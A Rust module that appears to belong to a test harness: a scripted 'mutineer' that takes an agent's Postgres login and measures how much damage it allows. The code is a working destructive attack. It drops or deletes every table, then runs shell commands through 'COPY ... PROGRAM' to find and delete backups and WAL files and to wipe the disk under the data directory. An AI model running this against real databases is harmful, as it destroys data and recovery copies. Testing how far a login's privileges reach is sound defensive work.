//! The attacker. It gets the agent's login and nothing else.

use std::time::{Duration, Instant};

use anyhow::{Context, Result, bail};
use serde::Serialize;
use tokio::time::sleep;
use tokio_postgres::error::{DbError, SqlState};
use tokio_postgres::{Client, SimpleQueryMessage};

use crate::ship::ShipLogin;
use crate::snapshot::table_name;

/// Anything that can turn on the ship. v0.1 has one: a fixed script.
pub trait Mutineer {
    fn attack(&self, login: &ShipLogin, started: Instant) -> impl Future<Output = Result<Attack>> + Send;
}

#[derive(Clone, Debug, Serialize)]
pub struct Attack {
    /// The powers of the login that made the damage possible.
    pub access: Vec<String>,
    pub steps: Vec<Step>,
}

#[derive(Clone, Debug, Serialize)]
pub struct Step {
    /// Time since the attack began.
    #[serde(serialize_with = "crate::verdict::seconds")]
    pub at: Duration,
    pub action: String,
    pub outcome: StepOutcome,
}

#[derive(Clone, Debug, PartialEq, Eq, Serialize)]
#[serde(rename_all = "snake_case")]
pub enum StepOutcome {
    Done {
        detail: String,
    },
    /// Postgres said this login is not allowed to.
    Refused {
        reason: String,
    },
    /// It failed for another reason, such as the server dying halfway or a new order getting in the way.
    Broken {
        reason: String,
    },
}

/// Drops the tables, hunts down the backups, then wipes the disk under the database.
#[derive(Default)]
pub struct Wipe {
    /// The pause before each step. A slower attack leaves time to react.
    pub pace: Duration,
}

pub const WIPE_ACTION: &str = "Wipe the database's disk";

/// Lists every backup folder and change log file on the server.
const SEARCH: &str = r#"find / \( -path /proc -o -path /sys \) -prune -o -regextype posix-extended \( -name backup_label -o -regex ".*/[0-9A-F]{24}" \) -print 2>/dev/null || true"#;

/// Empties the disk that holds the database, and only that disk. Postgres may still be writing, so it
/// tries a few times.
const WIPE_DISK: &str = r#"disk=$(df --output=target "$PGDATA" | tail -n 1); test -n "$disk" && test "$disk" != / || exit 1; for try in 1 2 3 4 5; do find "$disk" -xdev -mindepth 1 -delete && exit 0; done; exit 1"#;

impl Mutineer for Wipe {
    async fn attack(&self, login: &ShipLogin, started: Instant) -> Result<Attack> {
        let client = login.connect().await.context("the attacker could not log in")?;
        let access = own_access(&client).await?;
        let mut run = Run {
            client,
            started,
            pace: self.pace,
            steps: Vec::new(),
        };
        // Losing the connection ends the attack, whether it broke the server or somebody cut it off.
        match run.wipe().await {
            Err(error) if !run.cut_off().await => Err(error),
            _ => Ok(Attack {
                access,
                steps: run.steps,
            }),
        }
    }
}

struct Run {
    client: Client,
    started: Instant,
    pace: Duration,
    steps: Vec<Step>,
}

impl Run {
    async fn wipe(&mut self) -> Result<()> {
        // A table can be protected by rows that point to it, so try again while that still helps.
        let mut left = tables(&self.client).await?;
        while !left.is_empty() {
            let before = left.len();
            let mut blocked = Vec::new();
            for (name, quoted) in left {
                let drop = format!("drop table {quoted} cascade");
                match self.step(format!("Drop table {name}"), &drop).await? {
                    StepOutcome::Refused { .. } => {}
                    _ => continue,
                }
                let delete = format!("delete from {quoted}");
                let outcome = self.step(format!("Delete every row in {name}"), &delete).await?;
                if matches!(outcome, StepOutcome::Broken { .. }) {
                    blocked.push((name, quoted));
                }
            }
            left = if blocked.len() < before { blocked } else { vec![] };
        }

        attempt(&self.client, "create temp table found (path text)").await;
        let search = format!("copy found from program {}", literal(SEARCH));
        let search = self.step("Search the server for backups".into(), &search).await?;
        if matches!(search, StepOutcome::Done { .. }) {
            for folder in backup_folders(&self.client).await? {
                let delete = format!("find {} -xdev -delete", shell_word(&folder));
                let delete = format!("copy (select 1) to program {}", literal(&delete));
                self.step(format!("Delete the backup in {folder}"), &delete)
                    .await?;
            }
        }
        let wipe = format!("copy (select 1) to program {}", literal(WIPE_DISK));
        self.step(WIPE_ACTION.into(), &wipe).await.map(drop)
    }

    /// Tries one thing and records it. A repeated step replaces its earlier result.
    async fn step(&mut self, action: String, sql: &str) -> Result<StepOutcome> {
        sleep(self.pace).await;
        if self.client.is_closed() {
            bail!("the connection is closed");
        }
        let outcome = attempt(&self.client, sql).await;
        self.steps.retain(|step| step.action != action);
        self.steps.push(Step {
            at: self.started.elapsed(),
            action,
            outcome: outcome.clone(),
        });
        if matches!(outcome, StepOutcome::Broken { .. }) && self.cut_off().await {
            bail!("the connection was closed");
        }
        Ok(outcome)
    }

    /// Whether the connection is gone. The news can arrive just after the error that caused it.
    async fn cut_off(&self) -> bool {
        for _ in 0..20 {
            if self.client.is_closed() {
                return true;
            }
            sleep(Duration::from_millis(10)).await;
        }
        false
    }
}

/// Every ordinary table outside Postgres's own schemas.
const TABLES: &str = "select c.oid, c.relname::text as name, n.nspname::text as schema, c.relowner
    from pg_class c join pg_namespace n on n.oid = c.relnamespace
    where c.relkind in ('r', 'p') and not c.relispartition
      and n.nspname <> 'information_schema' and n.nspname !~ '^pg_'";

/// Each table's name for people and its quoted name for SQL.
async fn tables(client: &Client) -> Result<Vec<(String, String)>> {
    let sql = format!(
        "select schema, name, format('%I.%I', schema, name)
         from ({TABLES}) tables order by schema, name desc"
    );
    let rows = client.query(&sql, &[]).await?;
    Ok(rows
        .iter()
        .map(|row| (table_name(row.get(0), row.get(1)), row.get(2)))
        .collect())
}

/// The powers of the login that decide how much damage it can do.
async fn own_access(client: &Client) -> Result<Vec<String>> {
    let sql = format!(
        "select (select rolsuper from pg_roles where rolname = current_user), count(*),
                count(*) filter (where pg_has_role(relowner, 'usage')),
                count(*) filter (where has_table_privilege(oid, 'delete'))
         from ({TABLES}) tables"
    );
    let row = client.query_one(&sql, &[]).await?;
    let (superuser, all): (bool, i64) = (row.get(0), row.get(1));
    let (owned, deletable): (i64, i64) = (row.get(2), row.get(3));
    if superuser {
        return Ok(vec!["the app login is a database superuser".into()]);
    }
    let share = |part| {
        if part == all {
            "every table".to_string()
        } else {
            format!("{part} of {all} tables")
        }
    };
    let mut powers = Vec::new();
    if owned > 0 {
        powers.push(format!(
            "the app login owns {}, so it can drop them",
            share(owned)
        ));
    }
    if deletable > 0 {
        powers.push(format!(
            "the app login can delete the rows of {}",
            share(deletable)
        ));
    }
    Ok(powers)
}

async fn attempt(client: &Client, sql: &str) -> StepOutcome {
    match client.simple_query(sql).await {
        Ok(messages) => {
            let rows = messages.iter().find_map(|message| match message {
                SimpleQueryMessage::CommandComplete(rows) => Some(*rows),
                _ => None,
            });
            StepOutcome::Done {
                detail: format!("{} rows", rows.unwrap_or(0)),
            }
        }
        Err(error) => {
            let reason = error.as_db_error().map_or_else(|| error.to_string(), describe);
            if error.code() == Some(&SqlState::INSUFFICIENT_PRIVILEGE) {
                StepOutcome::Refused { reason }
            } else {
                StepOutcome::Broken { reason }
            }
        }
    }
}

/// What went wrong, without repeating text that a trigger in the database could have filled with data.
fn describe(answer: &DbError) -> String {
    // Postgres's own permission checks. They name objects and never quote rows.
    let own_words = matches!(answer.routine(), Some("aclcheck_error" | "DoCopy"));
    match answer.code() {
        _ if own_words => answer.message().to_string(),
        &SqlState::FOREIGN_KEY_VIOLATION => "other rows still point to it".into(),
        &SqlState::ADMIN_SHUTDOWN => "the login was cut off".into(),
        code => format!("Postgres error {}", code.code()),
    }
}

async fn backup_folders(client: &Client) -> Result<Vec<String>> {
    let live: String = client.query_one("show data_directory", &[]).await?.get(0);
    let rows = client.query("select path from found", &[]).await?;
    Ok(folders(rows.iter().map(|row| row.get(0)), &live))
}

/// The outermost folders holding the files, leaving out the running database itself.
fn folders<'a>(files: impl Iterator<Item = &'a str>, live: &str) -> Vec<String> {
    let inside = |path: &str, folder: &str| {
        path.strip_prefix(folder)
            .is_some_and(|rest| rest.starts_with('/'))
    };
    let mut parents: Vec<&str> = files
        .filter(|file| !inside(file, live))
        .filter_map(|file| file.rsplit_once('/').map(|(folder, _)| folder))
        .filter(|folder| !folder.is_empty())
        .collect();
    parents.sort_unstable();
    let mut kept: Vec<String> = Vec::new();
    for folder in parents {
        if !kept.iter().any(|outer| outer == folder || inside(folder, outer)) {
            kept.push(folder.to_string());
        }
    }
    kept
}

fn literal(text: &str) -> String {
    format!("'{}'", text.replace('\'', "''"))
}

fn shell_word(text: &str) -> String {
    format!("'{}'", text.replace('\'', r"'\''"))
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn only_backup_folders_outside_the_live_database_are_targets() {
        let files = [
            "/data/pgdata/pg_wal/000000010000000000000004",
            "/data/pgdata/backup_label",
            "/data/pgdata-copy/backup_label",
            "/data/backups/base/pg_wal/000000010000000000000002",
            "/data/backups/base/backup_label",
            "/data/backups/wal/000000010000000000000001",
            "/data/backups/wal/000000010000000000000002",
            "/backup_label",
        ];
        assert_eq!(
            folders(files.into_iter(), "/data/pgdata"),
            ["/data/backups/base", "/data/backups/wal", "/data/pgdata-copy"]
        );
    }

    #[test]
    fn paths_cannot_break_out_of_their_quotes() {
        assert_eq!(shell_word("/a'b"), r"'/a'\''b'");
        assert_eq!(literal("it's"), "'it''s'");
    }
}
